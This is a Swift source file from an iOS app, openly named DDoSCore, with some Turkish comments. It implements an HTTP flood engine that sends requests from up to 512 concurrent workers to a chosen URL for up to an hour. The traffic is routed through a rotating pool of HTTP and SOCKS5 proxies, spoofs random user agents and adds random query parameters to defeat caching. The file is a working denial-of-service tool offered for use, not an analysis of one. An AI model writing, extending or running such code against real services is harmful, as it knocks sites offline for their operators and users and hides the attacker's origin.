// Sources/Proxy/DDoSCore.swift
import Foundation
import Combine

// MARK: - Proxy

enum ProxyScheme: String { case http, https, socks5 }

struct ProxyConfig: Identifiable, Hashable {
    let id: String
    var scheme: ProxyScheme
    var host: String
    var port: Int
    var username: String?
    var password: String?

    init(scheme: ProxyScheme, host: String, port: Int,
         username: String? = nil, password: String? = nil) {
        self.scheme = scheme
        self.host = host
        self.port = port
        self.username = username
        self.password = password
        var raw = "\(scheme.rawValue)://"
        if let u = username, let p = password { raw += "\(u):\(p)@" }
        if host.contains(":") { raw += "[\(host)]:\(port)" } else { raw += "\(host):\(port)" }
        self.id = raw
    }

    var display: String { id }

    // iOS CFNetwork HTTP(S) proxy auth bu anahtarlar ile challenge'a yanıt verir.
    // SOCKS5 için CFNetwork auth anahtarı yok; kullanıcı adı/şifre yalnızca sözlükte görünür.
    var connectionProxyDictionary: [AnyHashable: Any]? {
        let h = host.contains(":") ? "[\(host)]" : host
        switch scheme {
        case .http, .https:
            var d: [AnyHashable: Any] = [
                "HTTPEnable": 1, "HTTPProxy": h, "HTTPPort": port,
                "HTTPSEnable": 1, "HTTPSProxy": h, "HTTPSPort": port
            ]
            if let u = username, let p = password {
                d["HTTPProxyUsername"] = u
                d["HTTPProxyPassword"] = p
                d["HTTPSProxyUsername"] = u
                d["HTTPSProxyPassword"] = p
            }
            return d
        case .socks5:
            return [
                "SOCKSEnable": 1,
                "SOCKSProxy": h,
                "SOCKSPort": port,
                "SOCKSVersion": 5
            ]
        }
    }
}

enum ProxyParser {
    static func parse(_ raw: String) -> ProxyConfig? {
        let line = raw.trimmingCharacters(in: .whitespacesAndNewlines)
        guard !line.isEmpty, !line.hasPrefix("#") else { return nil }

        var scheme: ProxyScheme = .http
        var rest = line
        if let r = line.range(of: "://") {
            scheme = ProxyScheme(rawValue: String(line[line.startIndex..<r.lowerBound]).lowercased()) ?? .http
            rest = String(line[r.upperBound...])
        }

        var user: String? = nil, pass: String? = nil
        if let at = rest.lastIndex(of: "@") {
            let creds = String(rest[rest.startIndex..<at])
            rest = String(rest[rest.index(after: at)...])
            if let c = creds.firstIndex(of: ":") {
                user = String(creds[creds.startIndex..<c])
                pass = String(creds[creds.index(after: c)...])
            } else { user = creds }
        }

        let hp: (String, Int)?
        if rest.hasPrefix("[") {
            guard let close = rest.firstIndex(of: "]") else { return nil }
            let host = String(rest[rest.index(after: rest.startIndex)..<close])
            let after = rest[rest.index(after: close)...]
            guard after.hasPrefix(":") else { return nil }
            guard let port = Int(after.dropFirst()), (1...65535).contains(port), !host.isEmpty else { return nil }
            hp = (host, port)
        } else {
            let parts = rest.split(separator: ":", omittingEmptySubsequences: false)
            if parts.count == 2, let port = Int(parts[1]),
               (1...65535).contains(port), !parts[0].isEmpty {
                hp = (String(parts[0]), port)
            } else if parts.count > 2, let port = Int(parts.last!),
                      (1...65535).contains(port) {
                let host = parts.dropLast().joined(separator: ":")
                guard !host.isEmpty else { return nil }
                hp = (host, port)
            } else { return nil }
        }
        guard let (host, port) = hp else { return nil }
        return ProxyConfig(scheme: scheme, host: host, port: port, username: user, password: pass)
    }

    static func parseMany(_ text: String) -> [ProxyConfig] {
        var seen = Set<String>()
        var out: [ProxyConfig] = []
        for line in text.split(whereSeparator: { $0 == "\n" || $0 == "\r" || $0 == "," || $0 == ";" }) {
            guard let p = parse(String(line)) else { continue }
            if seen.insert(p.id).inserted { out.append(p) }
        }
        return out
    }
}

// MARK: - Store

@MainActor
final class ProxyStore: ObservableObject {
    @Published private(set) var proxies: [ProxyConfig] = []
    @Published private(set) var cooldownCount: Int = 0
    @Published var rawText: String = "" {
        didSet { UserDefaults.standard.set(rawText, forKey: Self.key) }
    }
    private static let key = "proxy.list.raw"
    private let lock = NSLock()
    private var idx = 0
    private var shuffled: [ProxyConfig] = []
    private var cooldown: [String: Date] = [:]
    private var timer: Timer?

    init() {
        rawText = UserDefaults.standard.string(forKey: Self.key) ?? ""
        reload()
        timer = Timer.scheduledTimer(withTimeInterval: 5, repeats: true) { [weak self] _ in
            Task { @MainActor in self?.pruneCooldown() }
        }
    }
    deinit { timer?.invalidate() }

    func reload() {
        let list = ProxyParser.parseMany(rawText)
        let ids = Set(list.map { $0.id })
        lock.lock()
        proxies = list
        shuffled = list.shuffled()
        idx = 0
        cooldown = cooldown.filter { ids.contains($0.key) }
        let c = cooldown.count
        lock.unlock()
        cooldownCount = c
    }

    func save() { reload() }

    func clear() {
        rawText = ""
        lock.lock(); proxies = []; shuffled = []; cooldown = [:]; lock.unlock()
        cooldownCount = 0
    }

    func next() -> ProxyConfig? {
        let now = Date()
        lock.lock(); defer { lock.unlock() }
        guard !shuffled.isEmpty else { return nil }
        for _ in 0..<shuffled.count {
            if idx >= shuffled.count { shuffled.shuffle(); idx = 0 }
            let p = shuffled[idx]; idx += 1
            if let until = cooldown[p.id], until > now { continue }
            return p
        }
        return nil
    }

    func markFailure(_ proxy: ProxyConfig, cooldownSeconds: TimeInterval = 30) {
        lock.lock()
        let now = Date()
        if let until = cooldown[proxy.id], until > now { lock.unlock(); return }
        cooldown[proxy.id] = now.addingTimeInterval(cooldownSeconds)
        let c = cooldown.count
        lock.unlock()
        cooldownCount = c
    }

    private func pruneCooldown() {
        let now = Date()
        lock.lock()
        let before = cooldown.count
        cooldown = cooldown.filter { $0.value > now }
        let after = cooldown.count
        lock.unlock()
        if before != after { cooldownCount = after }
    }

    var count: Int { proxies.count }
}

// MARK: - Stats / Log

struct DDoSStats: Equatable {
    var sent: Int = 0
    var success: Int = 0
    var failed: Int = 0
    var bytes: Int = 0
    var rps: Double = 0
    var avgLatencyMs: Double = 0
    var startedAt: Date = Date()
}

enum DDoSErrorKind: String, Hashable {
    case timeout, dns, refused, tls, proxy, cancelled, other
}

struct LogEntry: Identifiable, Hashable {
    let id = UUID()
    let ts: Date
    let method: String
    let path: String
    let proxy: String
    let status: Int
    let ms: Int
    let bytes: Int
    let error: String?
}

final class LogRing {
    private let lock = NSLock()
    private var buf: [LogEntry] = []
    private let cap: Int
    init(cap: Int = 200) { self.cap = cap }

    func append(_ e: LogEntry) {
        lock.lock(); defer { lock.unlock() }
        buf.append(e)
        if buf.count > cap { buf.removeFirst(buf.count - cap) }
    }
    func snapshot() -> [LogEntry] {
        lock.lock(); defer { lock.unlock() }
        return buf
    }
    func clear() { lock.lock(); buf.removeAll(); lock.unlock() }
}

enum RandomUA {
    static let pool: [String] = [
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_0) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
        "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Mobile Safari/537.36",
        "curl/8.6.0", "python-requests/2.31.0",
        "Mozilla/5.0 (X11; Linux x86_64; rv:124.0) Gecko/20100101 Firefox/124.0"
    ]
    static func next() -> String { pool.randomElement() ?? pool[0] }
}

// MARK: - Session cache (LRU, proxy başına)

final class SessionCache {
    private let lock = NSLock()
    private var cache: [String: URLSession] = [:]
    private var order: [String] = []
    private let cap: Int
    init(cap: Int = 48) { self.cap = cap }

    func session(for key: String, build: () -> URLSession) -> URLSession {
        lock.lock()
        if let s = cache[key] {
            if let i = order.firstIndex(of: key) {
                order.remove(at: i); order.append(key)
            }
            lock.unlock()
            return s
        }
        lock.unlock()
        let s = build()
        lock.lock()
        if let existing = cache[key] {
            lock.unlock()
            s.invalidateAndCancel()
            return existing
        }
        cache[key] = s
        order.append(key)
        var evicted: URLSession?
        if order.count > cap {
            let old = order.removeFirst()
            evicted = cache.removeValue(forKey: old)
        }
        lock.unlock()
        evicted?.invalidateAndCancel()
        return s
    }

    func invalidateAll() {
        lock.lock()
        let all = Array(cache.values)
        cache.removeAll(); order.removeAll()
        lock.unlock()
        all.forEach { $0.invalidateAndCancel() }
    }
}

// MARK: - Engine

@MainActor
final class DDoSEngine: ObservableObject {
    @Published private(set) var stats = DDoSStats()
    @Published private(set) var running = false
    @Published private(set) var errors: [DDoSErrorKind: Int] = [:]
    @Published private(set) var logs: [LogEntry] = []

    private var workers: [Task<Void, Never>] = []
    private var ticker: Task<Void, Never>?
    private weak var store: ProxyStore?
    private let cLock = NSLock()
    private var sentC = 0, okC = 0, failC = 0, bytesC = 0
    private var latSum: Double = 0
    private var latCount: Int = 0
    private var errorsC: [DDoSErrorKind: Int] = [:]
    private var stopFlag = false
    private var sessionCache = SessionCache(cap: 48)
    private let logRing = LogRing(cap: 200)
    private var publishLogs = false
    private var baseConfig = URLSessionConfiguration.ephemeral

    func attach(store: ProxyStore) { self.store = store }

    func setPublishLogs(_ v: Bool) {
        publishLogs = v
        if v { logs = logRing.snapshot() }
    }

    func clearLogs() { logRing.clear(); logs = [] }

    func start(url: URL, method: String, headers: [String: String],
               body: Data?, concurrency: Int, duration: TimeInterval,
               randomizePath: Bool) {
        guard !running else { return }
        guard let scheme = url.scheme?.lowercased(),
              scheme == "http" || scheme == "https" else { return }
        guard url.host != nil else { return }
        if let body, body.count > 1_048_576 { return }

        running = true
        cLock.lock()
        sentC = 0; okC = 0; failC = 0; bytesC = 0
        latSum = 0; latCount = 0
        errorsC = [:]
        stopFlag = false
        cLock.unlock()
        errors = [:]
        logs = []
        logRing.clear()
        stats = DDoSStats(startedAt: Date())

        sessionCache = SessionCache(cap: 48)

        let cfg = URLSessionConfiguration.ephemeral
        cfg.timeoutIntervalForRequest = 10
        cfg.timeoutIntervalForResource = 15
        cfg.requestCachePolicy = .reloadIgnoringLocalCacheData
        cfg.httpShouldSetCookies = false
        cfg.httpCookieAcceptPolicy = .never
        cfg.waitsForConnectivity = false
        cfg.httpAdditionalHeaders = headers
        baseConfig = cfg

        let deadline = Date().addingTimeInterval(min(max(duration, 1), 3600))
        let n = max(1, min(concurrency, 512))
        let m = method.uppercased()
        let allowBody = !(m == "GET" || m == "HEAD")

        for _ in 0..<n {
            let t = Task.detached(priority: .high) { [weak self] in
                guard let self else { return }
                await self.worker(url: url, method: m,
                                  headers: headers,
                                  body: allowBody ? body : nil,
                                  deadline: deadline,
                                  randomizePath: randomizePath)
            }
            workers.append(t)
        }

        ticker = Task { [weak self] in
            guard let self else { return }
            while Date() < deadline {
                try? await Task.sleep(nanoseconds: 500_000_000)
                if Task.isCancelled { break }
                await MainActor.run { self.tick() }
                let alive = await self.running
                if !alive { break }
            }
            await MainActor.run { self.finish() }
        }
    }

    func stop() { finish() }

    private func finish() {
        guard running else { return }
        cLock.lock(); stopFlag = true; cLock.unlock()
        running = false
        workers.forEach { $0.cancel() }
        workers.removeAll()
        ticker?.cancel(); ticker = nil
        tick()
        let cache = sessionCache
        Task.detached {
            try? await Task.sleep(nanoseconds: 500_000_000)
            cache.invalidateAll()
        }
    }

    private func tick() {
        cLock.lock()
        let s = sentC, ok = okC, f = failC, b = bytesC
        let e = errorsC
        let ls = latSum, lc = latCount
        cLock.unlock()
        let elapsed = max(0.001, Date().timeIntervalSince(stats.startedAt))
        var next = stats
        next.sent = s; next.success = ok; next.failed = f; next.bytes = b
        next.rps = Double(s) / elapsed
        next.avgLatencyMs = lc > 0 ? ls / Double(lc) : 0
        stats = next
        errors = e
        if publishLogs { logs = logRing.snapshot() }
    }

    private nonisolated func worker(url: URL, method: String,
                                    headers: [String: String], body: Data?,
                                    deadline: Date, randomizePath: Bool) async {
        let baseComps = URLComponents(url: url, resolvingAgainstBaseURL: false)
        let pathBase = url.path.isEmpty ? "/" : url.path

        while !Task.isCancelled && Date() < deadline {
            let outcome: (hasPool: Bool, proxy: ProxyConfig?) = await MainActor.run { [weak store] in
                guard let store, store.count > 0 else { return (false, nil) }
                return (true, store.next())
            }
            if outcome.hasPool && outcome.proxy == nil {
                try? await Task.sleep(nanoseconds: 50_000_000)
                continue
            }
            let proxy = outcome.proxy
            let key = proxy?.display ?? "direct"

            let h = normalizedHeaders(headers)
            let session: URLSession = await MainActor.run {
                self.sessionCache.session(for: key) {
                    let cfg = self.baseConfig.copy() as! URLSessionConfiguration
                    if let proxy, let dict = proxy.connectionProxyDictionary {
                        cfg.connectionProxyDictionary = dict
                    }
                    return URLSession(configuration: cfg)
                }
            }

            var target = url
            if randomizePath, var comps = baseComps {
                var items = comps.queryItems ?? []
                items.append(URLQueryItem(name: "r",
                                          value: String(UUID().uuidString.prefix(8))))
                comps.queryItems = items
                if let t = comps.url { target = t }
            }

            var req = URLRequest(url: target)
            req.httpMethod = method
            req.httpBody = body
            req.setValue("no-store", forHTTPHeaderField: "Cache-Control")
            for (k, v) in h { req.setValue(v, forHTTPHeaderField: k) }

            let t0 = Date()
            do {
                let (data, resp) = try await session.data(for: req)
                let ms = Int(Date().timeIntervalSince(t0) * 1000)
                let code = (resp as? HTTPURLResponse)?.statusCode ?? 0
                let ok = (200...399).contains(code)
                record(sent: true, ok: ok, bytes: data.count, ms: ms,
                       err: ok ? nil : .other,
                       log: LogEntry(ts: Date(), method: method,
                                     path: pathBase, proxy: key,
                                     status: code, ms: ms, bytes: data.count,
                                     error: ok ? nil : "http"))
                if !ok, let proxy {
                    await MainActor.run { [weak store] in store?.markFailure(proxy) }
                }
            } catch is CancellationError {
                return
            } catch {
                let ms = Int(Date().timeIntervalSince(t0) * 1000)
                let kind = classify(error)
                record(sent: true, ok: false, bytes: 0, ms: -1,
                       err: kind,
                       log: LogEntry(ts: Date(), method: method,
                                     path: pathBase, proxy: key,
                                     status: 0, ms: ms, bytes: 0,
                                     error: kind.rawValue))
                if (kind == .proxy || kind == .timeout || kind == .refused),
                   let proxy {
                    await MainActor.run { [weak store] in store?.markFailure(proxy) }
                }
            }
        }
    }

    private nonisolated func normalizedHeaders(_ headers: [String: String]) -> [String: String] {
        var out: [String: String] = [:]
        let blocked: Set<String> = ["host", "content-length", "connection", "proxy-authorization"]
        var ua: String?
        for (k, v) in headers {
            let lk = k.lowercased()
            if blocked.contains(lk) { continue }
            if lk == "user-agent" {
                if v.lowercased() != "auto" { ua = v }
                continue
            }
            if v.lowercased() == "auto" { continue }
            out[k] = v
        }
        out["User-Agent"] = ua ?? RandomUA.next()
        return out
    }

    private nonisolated func classify(_ e: Error) -> DDoSErrorKind {
        let ns = e as NSError
        if ns.domain == NSURLErrorDomain {
            switch ns.code {
            case NSURLErrorTimedOut: return .timeout
            case NSURLErrorCannotFindHost, NSURLErrorDNSLookupFailed: return .dns
            case NSURLErrorCannotConnectToHost, NSURLErrorNetworkConnectionLost: return .refused
            case NSURLErrorSecureConnectionFailed, NSURLErrorServerCertificateUntrusted: return .tls
            case NSURLErrorCancelled: return .cancelled
            default: return .other
            }
        }
        return .other
    }

    private nonisolated func record(sent: Bool, ok: Bool, bytes: Int, ms: Int,
                                    err: DDoSErrorKind?, log: LogEntry) {
        cLock.lock()
        let skip = stopFlag
        if !skip {
            if sent { sentC += 1 }
            if ok { okC += 1 } else { failC += 1 }
            bytesC += bytes
            if ms >= 0 { latSum += Double(ms); latCount += 1 }
            if let err { errorsC[err, default: 0] += 1 }
        }
        cLock.unlock()
        if !skip { logRing.append(log) }
    }
}
